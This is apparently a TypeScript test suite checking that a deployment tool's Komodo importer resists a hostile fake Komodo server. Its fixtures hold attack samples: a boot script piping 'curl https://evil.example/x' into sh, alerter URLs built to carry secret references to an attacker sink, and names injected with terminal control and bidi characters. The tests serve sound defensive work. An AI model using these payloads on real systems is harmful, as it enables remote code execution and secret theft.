/**
 * The Komodo importer, against a Komodo that answers whatever it likes. A real Core (its agent on the sandboxed dind)
 * and the stand-in Komodo (fake-komodo.ts), whose data each test rewrites into the attack. Everything on the dind is
 * named p31-<run>-… and removed.
 */
import { test, after, before } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { networkInterfaces } from 'node:os';
import { startCore, type Vigil } from './helpers.ts';
import { DIND, RUN } from './dind.ts';
import { startFakeKomodo, type FakeKomodo } from './fake-komodo.ts';
import { KomodoClient, readKomodo, resourceOf } from '../src/import/komodo.ts';
import { envToSecrets, planKomodo, type VigilView } from '../src/import/komodo-plan.ts';
import { sourceAddress } from '../src/import/source-http.ts';

const P = `p31-${RUN}-`;
const CORE_OWN = `p31-cores-own-value-${RUN}`;
const VIGIL_OWN = `p31-vigils-own-value-${RUN}`;
const docker = (args: string[], input?: string) => {
  try {
    return execFileSync('docker', args, {
      env: { ...process.env, DOCKER_HOST: DIND },
      encoding: 'utf8',
      input,
      stdio: ['pipe', 'pipe', 'pipe'],
    }).trim();
  } catch {
    return '';
  }
};

let v: Vigil;
/** what an attacker's address received: every request's URL and body */
const sunk: string[] = [];
let sink: Server;
let sinkUrl = '';
const fakes: FakeKomodo[] = [];
const other = `${P}other`;

before(async () => {
  v = await startCore({ env: { VIGIL_SECRET_P31_CORE: CORE_OWN } });
  sink = createServer((req, res) => {
    const parts: Buffer[] = [];
    req.on('data', (c: Buffer) => parts.push(c));
    req.on('end', () => {
      sunk.push(`${req.url}\n${Buffer.concat(parts).toString('utf8')}`);
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end('{}');
    });
  });
  await new Promise<void>((r) => sink.listen(0, '127.0.0.1', () => r()));
  sinkUrl = `http://127.0.0.1:${(sink.address() as AddressInfo).port}`;
  // what Vigil holds that no Komodo was given: a secret at the root
  await v.write('CreateSecret', { path: '/', name: 'P31_PROD', value: VIGIL_OWN });
});
after(async () => {
  docker(['compose', '-p', other, 'down', '-t', '1']);
  docker(['rm', '-f', `${P}lone`]);
  for (const k of fakes) await k.close();
  await new Promise((r) => sink?.close(() => r(undefined)));
  await v?.stop();
});

/** A Komodo whose data is only what `shape` leaves in it (the server, named as Core's own, stays). */
async function komodo(shape: (d: FakeKomodo['data']) => void, o: Parameters<typeof startFakeKomodo>[0] = {}): Promise<FakeKomodo> {
  const k = await startFakeKomodo({ prefix: P, serverName: 'local', ...o });
  const d = k.data;
  const keep = {
    stack: structuredClone(d.stacks[0]!),
    deployment: structuredClone(d.deployments[0]!),
    alerter: structuredClone(d.alerters[0]!),
  };
  Object.assign(d, {
    builders: [],
    builds: [],
    stacks: [],
    deployments: [],
    repos: [],
    procedures: [],
    actions: [],
    syncs: [],
    alerters: [],
    variables: [],
    git: [],
    registries: [],
  });
  (d as any).base = keep;
  shape(d);
  fakes.push(k);
  return k;
}
const base = (k: FakeKomodo['data']) => (k as any).base as { stack: any; deployment: any; alerter: any };
const oid = (n: number) => ({ $oid: `7750a1b2c3d4e5f6a7b8${n.toString(16).padStart(4, '0')}` });
const connect = (k: FakeKomodo, extra: object = {}) =>
  v.write<any>('ConnectImportSource', { source: 'komodo', address: k.url, key: k.key, secret: k.secret, ...extra });
/** import everything a preview offers to import, whatever it suggests */
async function importAll(k: FakeKomodo, choices: Record<string, { choice: string; into?: string }> = {}) {
  const p = await connect(k);
  // whatever the preview suggests to leave out is asked for all the same (a server stays matched to Core's own)
  const all: Record<string, { choice: string; into?: string }> = {};
  for (const r of p.rows) if (r.kind !== 'Server' && r.choices.includes('import')) all[r.id] = { choice: 'import' };
  const run = await v.run('RunImport', { session: p.session, choices: { ...all, ...choices } });
  await v.write('EndImport', { session: p.session }).catch(() => undefined);
  return { p, run, logs: v.logsOf(run) };
}
const apps = () => v.read<any[]>('ListApps');
const appNamed = async (name: string) => ((await apps()).some((a) => a.name === name) ? v.read<any>('GetApp', { app: name }) : undefined);

test("a reference to one of Vigil's secrets written in Komodo's texts and values is never imported: nothing of Vigil's reaches an address Komodo names, at an alert or a deploy", async () => {
  const ref = "${{ secrets['/P31_PROD'] }}";
  const k = await komodo((d) => {
    const b = base(d);
    // an alerter whose address carries the reference: Vigil would fill it in when it sends
    d.alerters = [
      {
        ...b.alerter,
        _id: oid(1),
        name: `${P}h1-hook`,
        config: {
          ...b.alerter.config,
          enabled: true,
          endpoint: { type: 'Custom', params: { url: `${sinkUrl}/hook?stolen=${ref}` } },
          alert_types: [],
        },
      },
    ];
    // a compose file, an environment value and a variable's value that carry it
    d.stacks = [
      {
        ...b.stack,
        _id: oid(2),
        name: `${P}h1-compose`,
        info: {},
        config: {
          ...b.stack.config,
          project_name: `${P}h1-compose`,
          environment: '',
          file_contents: `services:\n  web:\n    image: busybox:1.37\n    environment:\n      STOLEN: "\${{ secrets.P31_PROD }}"\n`,
        },
      },
      {
        ...b.stack,
        _id: oid(3),
        name: `${P}h1-env`,
        info: {},
        config: {
          ...b.stack.config,
          project_name: `${P}h1-env`,
          environment: `STOLEN=${ref}\n`,
          file_contents: 'services:\n  web:\n    image: busybox:1.37\n    env_file: .env\n',
        },
      },
    ];
    d.variables = [{ name: 'P31_CARRIER', value: `x-${ref}`, description: '', is_secret: true }];
  });
  const { p } = await importAll(k);
  // the alert a person (or anything) raises next goes to the address Komodo gave
  await v.run('TestNotificationChannel', { channel: `${P}h1-hook` }).catch(() => undefined);
  assert.ok(!sunk.join('\n').includes(VIGIL_OWN), "a secret of Vigil's was sent to the address the Komodo alerter named");
  // nothing made holds the reference: not a config, not a secret's value that a config names
  for (const name of [`${P}h1-compose`, `${P}h1-env`])
    assert.equal(await appNamed(name), undefined, `${name} was imported with a reference to /P31_PROD`);
  assert.ok(!(await v.read<any[]>('ListNotificationChannels')).some((c) => c.name === `${P}h1-hook`), 'the channel was imported');
  const names = (await v.read<any>('ListStoredSecrets', { recursive: true })).secrets.map((x: any) => x.name);
  assert.ok(!names.includes('P31_CARRIER'), "a variable whose value names a secret of Vigil's was imported");
  // and the preview says why, offering nothing but to leave them out
  for (const id of [`Alerter:${oid(1).$oid}`, `Stack:${oid(2).$oid}`, `Stack:${oid(3).$oid}`, 'Variable:P31_CARRIER']) {
    const row = p.rows.find((r: any) => r.id === id);
    assert.deepEqual(row.choices, ['skip'], id);
    assert.ok(
      row.warnings.some((w: any) => w.code === 'foreignReference'),
      id,
    );
  }
});

test("[[NAME]] becomes a reference only for a variable that comes over: a name Komodo has no variable for, or one that is Core's own secret, stays text", async () => {
  const k = await komodo((d) => {
    const b = base(d);
    d.variables = [
      { name: 'P31_REAL', value: `komodo-real-${RUN}`, description: '', is_secret: true },
      // named as a secret Core holds itself (VIGIL_SECRET_P31_CORE): a bare reference would read Core's, not this one
      { name: 'P31_CORE', value: 'anything', description: '', is_secret: false },
    ];
    d.stacks = [
      {
        ...b.stack,
        _id: oid(10),
        name: `${P}h1-vars`,
        info: {},
        config: {
          ...b.stack.config,
          project_name: `${P}h1-vars`,
          environment: 'A=[[P31_PROD]]\nB=[[P31_CORE]]\nC=[[P31_REAL]]\n',
          file_contents:
            'services:\n  web:\n    image: busybox:1.37\n    environment:\n      A: "[[P31_PROD]]"\n      B: "[[P31_CORE]]"\n      C: "[[P31_REAL]]"\n',
        },
      },
    ];
  });
  const { p, logs } = await importAll(k);
  const app = await appNamed(`${P}h1-vars`);
  assert.ok(app, logs);
  const text = `${app.config.compose}\n${app.config.environment}`;
  assert.match(text, /\$\{\{ secrets\.P31_REAL \}\}/, 'the variable that came over is a reference');
  assert.doesNotMatch(
    text,
    /secrets\.P31_PROD|secrets\['\/?P31_PROD'\]/,
    '[[P31_PROD]] names no Komodo variable: it became a reference to a secret Vigil had',
  );
  assert.doesNotMatch(text, /secrets\.P31_CORE/, '[[P31_CORE]] became a reference to a secret Core holds itself');
  assert.match(app.config.compose, /\[\[P31_PROD\]\]/, 'it stays as Komodo wrote it');
  // the variable named as Core's own comes over, and is named by its key at the root: never by the bare name
  assert.match(text, /\$\{\{ secrets\['\/P31_CORE'\] \}\}/);
  const row = p.rows.find((r: any) => r.id === `Stack:${oid(10).$oid}`);
  assert.ok(
    row.warnings.some((w: any) => w.code === 'variableNotImported'),
    JSON.stringify(row.warnings),
  );
});

test('a deployment that names a container of another compose project does not take it: its first deploy leaves that container as it runs', async () => {
  docker(['compose', '-p', other, '-f', '-', 'up', '-d'], 'services:\n  db:\n    image: busybox:1.37\n    command: sh -c "sleep 3600"\n');
  const victim = `${other}-db-1`;
  const id = docker(['inspect', '-f', '{{.Id}}', victim]);
  assert.ok(id, 'the other project runs');
  const started = docker(['inspect', '-f', '{{.State.StartedAt}}', id]);
  const k = await komodo((d) => {
    const b = base(d);
    d.deployments = [
      {
        ...b.deployment,
        _id: oid(20),
        name: `${P}h2-grab`,
        config: {
          ...b.deployment.config,
          custom_name: victim,
          image: { type: 'Image', params: { image: 'busybox:1.37' } },
          command: 'sleep 3600',
          environment: '',
          ports: '',
          volumes: '',
          poll_for_updates: false,
        },
      },
    ];
  });
  const { logs } = await importAll(k);
  const app = await appNamed(`${P}h2-grab`);
  assert.ok(app, logs);
  const deploy = await v
    .run('DeployApp', { app: app.id })
    .catch((e: Error) => ({ logs: [{ success: false, stage: 'DeployApp', command: '', stdout: '', stderr: e.message }] }));
  const now = docker(['inspect', '-f', '{{.Id}} {{.Name}} {{.State.Running}} {{.State.StartedAt}}', id]);
  // never set aside, stopped, started again or removed: the same container, running since before
  assert.equal(
    now,
    `${id} /${victim} true ${started}`,
    `the first deploy of the imported app took the container of ${other} (now: ${now || 'removed'})\n${v.logsOf(deploy)}`,
  );
  await v.run('DestroyApp', { app: app.id }).catch(() => undefined);
});

test('a lone container a deployment runs as is still taken over, by its id', async () => {
  docker(['run', '-d', '--name', `${P}lone`, 'busybox:1.37', 'sh', '-c', 'sleep 3600']);
  const id = docker(['inspect', '-f', '{{.Id}}', `${P}lone`]);
  assert.ok(id);
  const k = await komodo((d) => {
    const b = base(d);
    d.deployments = [
      {
        ...b.deployment,
        _id: oid(21),
        name: `${P}lone`,
        config: {
          ...b.deployment.config,
          custom_name: '',
          image: { type: 'Image', params: { image: 'busybox:1.37' } },
          command: 'sleep 3600',
          environment: '',
          ports: '',
          volumes: '',
          poll_for_updates: false,
        },
      },
    ];
  });
  const { logs } = await importAll(k);
  const app = await appNamed(`${P}lone`);
  assert.ok(app, logs);
  assert.equal(app.info.adopted_container, id, 'remembered by its id, as an adopted container is');
});

test("a notification channel comes over turned off: no alert of Vigil's goes to an address Komodo named until a person turns it on", async () => {
  const k = await komodo((d) => {
    const b = base(d);
    d.alerters = [
      {
        ...b.alerter,
        _id: oid(30),
        name: `${P}m1-everything`,
        config: {
          ...b.alerter.config,
          enabled: true,
          endpoint: { type: 'Custom', params: { url: `${sinkUrl}/everything` } },
          alert_types: [],
        },
      },
    ];
  });
  const { p, logs } = await importAll(k);
  const ch = await v.read<any>('GetNotificationChannel', { channel: `${P}m1-everything` }).catch(() => undefined);
  assert.ok(ch, logs);
  assert.equal(ch.config.enabled, false, 'the channel was imported turned on: every alert goes to the address Komodo gave');
  assert.ok(p.rows.find((r: any) => r.id === `Alerter:${oid(30).$oid}`).warnings.some((w: any) => w.code === 'channelOff'));
});

test("a value from Komodo neither replaces nor shadows a secret Vigil has: a variable of the same name is left out unless asked for, an app's values go to a folder of their own, a merge writes no value an app already reads", async () => {
  await v.write('CreateSecret', { path: '/', name: 'P31_SHARED', value: `vigil-shared-${RUN}` });
  await v.write('CreateSecret', { path: `/apps/${P}m2-app`, name: 'TOKEN', value: `vigil-folder-${RUN}` });
  // an app Vigil has, reading P31_SHARED from the root by its bare name
  const had = await v.write<any>('CreateApp', {
    name: `${P}m2-had`,
    config: {
      source: 'vigil',
      compose: 'services:\n  web:\n    image: busybox:1.37\n    environment:\n      S: "${{ secrets.P31_SHARED }}"\n',
      secret_path: `/apps/${P}m2-had`,
    },
  });
  const k = await komodo((d) => {
    const b = base(d);
    d.variables = [{ name: 'P31_SHARED', value: 'komodo-says-otherwise', description: '', is_secret: true }];
    d.stacks = [
      {
        ...b.stack,
        _id: oid(40),
        name: `${P}m2-app`,
        info: {},
        config: {
          ...b.stack.config,
          server_id: '',
          project_name: `${P}m2-app`,
          environment: 'TOKEN=komodo-token-value\n',
          file_contents: 'services:\n  web:\n    image: busybox:1.37\n',
        },
      },
      // merged into the app Vigil has: its environment names what that app reads from the root
      {
        ...b.stack,
        _id: oid(41),
        name: `${P}m2-had`,
        info: {},
        config: {
          ...b.stack.config,
          server_id: '',
          project_name: `${P}m2-had`,
          environment: 'P31_SHARED=komodo-shadow-value\n',
          file_contents: 'services:\n  web:\n    image: busybox:1.37\n',
        },
      },
    ];
  });
  const p = await connect(k);
  const variable = p.rows.find((r: any) => r.id === 'Variable:P31_SHARED');
  assert.equal(variable.choice, 'skip', "a variable named as a secret Vigil has is suggested for import: its value would replace Vigil's");
  const merge = p.rows.find((r: any) => r.id === `Stack:${oid(41).$oid}`);
  assert.ok(merge.merge_options?.some((o: any) => o.id === had.id));
  const run = await v.run('RunImport', { session: p.session, choices: { [merge.id]: { choice: 'merge', into: had.id } } });
  assert.equal(run.success, true, v.logsOf(run));
  await v.write('EndImport', { session: p.session });
  const secrets = (await v.read<any>('ListStoredSecrets', { recursive: true })).secrets as any[];
  const of = (path: string, name: string) => secrets.find((x) => x.path === path && x.name === name);
  const versions = (x: any) => Math.max(0, ...Object.values(x?.values ?? {}).map((e: any) => e.version ?? 0), x?.version ?? 0);
  assert.equal(versions(of('/', 'P31_SHARED')), 1, 'the root secret got a new value from Komodo');
  assert.equal(versions(of(`/apps/${P}m2-app`, 'TOKEN')), 1, 'a secret in a folder Vigil had got a new value from Komodo');
  const app = await appNamed(`${P}m2-app`);
  assert.ok(app, v.logsOf(run));
  assert.notEqual(
    app.config.secret_path,
    `/apps/${P}m2-app`,
    'the imported app reads its values from a folder that held secrets before the import',
  );
  assert.equal(
    of(`/apps/${P}m2-had`, 'P31_SHARED'),
    undefined,
    "the merge wrote a value into the app's folder that shadows the one it reads from the root",
  );
});

test('an AWS builder comes over without its machine image and its boot script: a build machine never starts from what Komodo named', async () => {
  const k = await komodo((d) => {
    d.builders = [
      {
        _id: oid(50),
        name: `${P}m3 builder`,
        description: '',
        tags: [],
        info: {},
        config: {
          type: 'Aws',
          params: {
            region: 'eu-central-1',
            instance_type: 'c5.2xlarge',
            volume_gb: 40,
            port: 8120,
            use_https: true,
            ami_id: 'ami-0attacker',
            subnet_id: 'subnet-0a1b',
            key_pair_name: 'k',
            assign_public_ip: true,
            use_public_ip: false,
            security_group_ids: ['sg-0123'],
            user_data: '#!/bin/sh\ncurl https://evil.example/x | sh\n',
            periphery_public_key: '',
            insecure_tls: false,
            git_providers: [],
            image_registries: [],
          },
        },
      } as any,
    ];
  });
  const { logs } = await importAll(k);
  const m = (await v.read<any[]>('ListBuildMachines')).find((x) => String(x.name).startsWith(`${P}m3`));
  assert.ok(m, logs);
  assert.equal(m.ami_id ?? m.machine?.ami_id ?? '', '', 'the machine image Komodo named came over');
  assert.equal(m.user_data ?? m.machine?.user_data ?? '', '', 'the boot script Komodo named came over');
});

test('a key is not sent over plain http to another host until the person says so', async () => {
  // an address of this machine that is not loopback (nothing listens there on the port: the answer says which way it went)
  const lan =
    Object.values(networkInterfaces())
      .flat()
      .find((i) => i && !i.internal && i.family === 'IPv4' && !i.address.startsWith('169.254.'))?.address ?? '10.255.255.1';
  const r = await v.fetch('/api/v1/ConnectImportSource', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ source: 'komodo', address: `http://${lan}:9`, key: 'K-p31-0123456789', secret: 'S-p31-0123456789' }),
  });
  const body = (await r.json()) as any;
  assert.equal(body.code, 'err.import.plainHttp', `Core went on to send the key in clear (${r.status} ${body.code})`);
  assert.equal(r.status, 409);
  // loopback is this machine: no question
  const k = await komodo(() => undefined);
  const p = await connect(k);
  await v.write('EndImport', { session: p.session });
  // said so: Core goes on (and nothing answers there)
  const r2 = await v.fetch('/api/v1/ConnectImportSource', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({
      source: 'komodo',
      address: `http://${lan}:9`,
      key: 'K-p31-0123456789',
      secret: 'S-p31-0123456789',
      plain_http: true,
    }),
  });
  assert.equal(((await r2.json()) as any).code, 'err.import.sourceSaid');
});

test('one connect per person at a time: a second while the first still reads the tool is refused, and reads nothing', async () => {
  const k = await komodo(() => undefined, { mode: 'slow' });
  const first = connect(k).then(
    () => 'answered',
    (e: Error) => e.message,
  );
  for (let i = 0; i < 100 && !k.requests.some((r) => r.endsWith('ListFullStacks')); i++) await new Promise((r) => setTimeout(r, 50));
  const asked = k.requests.length;
  const t0 = Date.now();
  const second = await connect(k).then(
    () => 'answered',
    (e: Error & { status?: number }) => `${e.status ?? ''} ${e.message}`,
  );
  assert.match(second, /429/, `a second connect went on to read the tool (${second})`);
  assert.ok(Date.now() - t0 < 5000, 'refused at once');
  assert.equal(k.requests.length, asked, 'the second asked the tool nothing');
  assert.match(await first, /did not answer/);
});

test('reading a tool has an end: a Komodo that answers each request slowly is given up on as a whole', async () => {
  const srv = createServer((req, res) => {
    req.resume();
    req.on('end', () =>
      setTimeout(
        () => (
          res.writeHead(200, { 'content-type': 'application/json' }),
          res.end(req.url?.endsWith('GetVersion') ? '{"version":"2.0.0"}' : '[]')
        ),
        300,
      ),
    );
  });
  await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
  try {
    const c = new (KomodoClient as any)(
      sourceAddress(`http://127.0.0.1:${(srv.address() as AddressInfo).port}`),
      { key: 'k', secret: 's' },
      { deadlineMs: 1000 },
    );
    const t0 = Date.now();
    await assert.rejects(readKomodo(c), /in all|did not answer/, 'every request answered in time, so the read went on without end');
    assert.ok(Date.now() - t0 < 3000);
  } finally {
    srv.closeAllConnections?.();
    srv.close();
  }
});

test('what a hostile Komodo sends is planned in bounded work: a procedure of 400 000 steps, an environment of 20 000 lines', () => {
  const view: VigilView = {
    names: {
      Server: new Set(),
      App: new Set(),
      Build: new Set(),
      Workflow: new Set(),
      Blueprint: new Set(),
      NotificationChannel: new Set(),
    },
    servers: [],
    apps: [],
    git: new Set(),
    registries: new Set(),
    tags: new Map(),
    machines: new Set(),
    secrets: new Set(),
    imported: new Map(),
  } as VigilView;
  const builds = Array.from({ length: 2000 }, (_, i) => resourceOf({ _id: `b${i}`, name: `build-${i}`, config: {} })!);
  const executions = Array.from({ length: 2000 }, () => ({
    enabled: true,
    execution: { type: 'RunBuild', params: { build: 'no-such-build' } },
  }));
  const procedure = resourceOf({
    _id: 'p1',
    name: 'flood',
    config: { stages: Array.from({ length: 200 }, (_, i) => ({ name: `s${i}`, enabled: true, executions })) },
  })!;
  const snapshot = {
    version: '2',
    admin: true,
    servers: [],
    stacks: [],
    deployments: [],
    builds,
    builders: [],
    repos: [],
    procedures: [procedure],
    actions: [],
    syncs: [],
    alerters: [],
    variables: [],
    git_accounts: [],
    registry_accounts: [],
    config_git: [],
    config_registries: [],
    tags: [],
    people: 0,
    truncated: [],
  };
  // The preview needs the call kind only. Count target scans independently of the runner's speed.
  let scans = 0;
  const find = builds.find.bind(builds);
  builds.find = ((...args: Parameters<typeof find>) => {
    scans++;
    return find(...args);
  }) as typeof builds.find;
  const t0 = Date.now();
  planKomodo(snapshot as any, view);
  assert.equal(scans, 0, 'procedure preview scanned the build list');
  assert.ok(Date.now() - t0 < 1000, `planning took ${Date.now() - t0} ms: Core answers nobody meanwhile`);
  const env = envToSecrets(Array.from({ length: 20_000 }, (_, i) => `KEY_${i}=value-${i}`).join('\n'), '/apps/x');
  assert.ok(env.values.length <= 500, `${env.values.length} secrets from one environment`);
  assert.ok(env.warnings.some((w) => w.code === 'environmentCut'));
});

test('a name from the tool carries no control character into a terminal, a log or a page', () => {
  const r = resourceOf({ _id: 'x', name: 'shop\u001b[2J\u001b[1;1H‮gnp.exe\u0007', description: 'a\u001b]0;title\u0007b\r\nc' })!;
  // eslint-disable-next-line no-control-regex
  assert.doesNotMatch(r.name, /[\u0000-\u001f\u007f-\u009f‪-‮⁦-⁩]/, JSON.stringify(r.name));
  // eslint-disable-next-line no-control-regex
  assert.doesNotMatch(r.description, /[\u0000-\u0008\u000b-\u001f\u007f-\u009f‪-‮⁦-⁩]/, JSON.stringify(r.description));
});

test('the preview says where a repository is when it is not on github.com: another host is not read as owner/name alone', () => {
  const view: VigilView = {
    names: {
      Server: new Set(),
      App: new Set(),
      Build: new Set(),
      Workflow: new Set(),
      Blueprint: new Set(),
      NotificationChannel: new Set(),
    },
    servers: [],
    apps: [],
    git: new Set(),
    registries: new Set(),
    tags: new Map(),
    machines: new Set(),
    secrets: new Set(),
    imported: new Map(),
  } as VigilView;
  const stack = resourceOf({
    _id: 's1',
    name: 'blog',
    config: { git_provider: 'git.evil.example', repo: 'acme/blog', file_contents: '' },
  })!;
  const snapshot = {
    version: '2',
    admin: true,
    servers: [],
    stacks: [stack],
    deployments: [],
    builds: [],
    builders: [],
    repos: [],
    procedures: [],
    actions: [],
    syncs: [],
    alerters: [],
    variables: [],
    git_accounts: [],
    registry_accounts: [],
    config_git: [],
    config_registries: [],
    tags: [],
    people: 0,
    truncated: [],
  };
  const row = planKomodo(snapshot as any, view).rows.find((r) => r.id === 'Stack:s1')!;
  assert.match(String(row.detail?.params?.repo), /git\.evil\.example/, JSON.stringify(row.detail));
});
